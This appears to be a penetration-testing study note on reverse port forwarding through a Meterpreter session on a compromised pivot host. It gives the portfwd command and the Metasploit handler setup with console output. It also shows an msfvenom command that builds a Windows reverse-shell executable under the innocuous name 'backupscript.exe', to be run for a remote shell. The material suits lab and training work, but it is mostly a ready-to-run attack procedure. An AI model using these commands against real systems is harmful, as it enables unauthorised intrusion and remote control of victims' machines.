
| Prerequisites                               |
| ------------------------------------------- |
| A meterpreter shell on the pivot host       |
| Connection to target host (or at least RCE) |

---

> [!NOTE] Description
> Once we have meterpreter session established on the pivot host and a connection to the target host, we can set up reverse port forwarding from within the meterpreter shell by asking it to open a listener on the pivot host and forward traffic from here to attac host localhost and a local port.

# Reverse Forwarding
```shell-session
portfwd add -R -l 8081 -p 1234 -L 10.10.14.18
```
The above command requests the Meterpreter session to forward all connections on port `1234` running on the pivot host to our attack host on local port (`-l`) `8081`. We need to also set up a handler on 8081 to catch the new shell.
# Setting Up A Handler
```shell-session
meterpreter > bg

[*] Backgrounding session 1...
msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp
payload => windows/x64/meterpreter/reverse_tcp
msf6 exploit(multi/handler) > set LPORT 8081 
LPORT => 8081
msf6 exploit(multi/handler) > set LHOST 0.0.0.0 
LHOST => 0.0.0.0
msf6 exploit(multi/handler) > run

[*] Started reverse TCP handler on 0.0.0.0:8081 
```
# Creating A Payload
The payload must connect to the pivot host on the pivot host listener port. In this example it will connect to `172.16.5.129`:`1234`:
```shell-session
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=172.16.5.129 -f exe -o backupscript.exe LPORT=1234
```
# Executing The Payload
Execute this to obtain a reverse shell. Check the output in meterpreter first session for forwarding errors. 


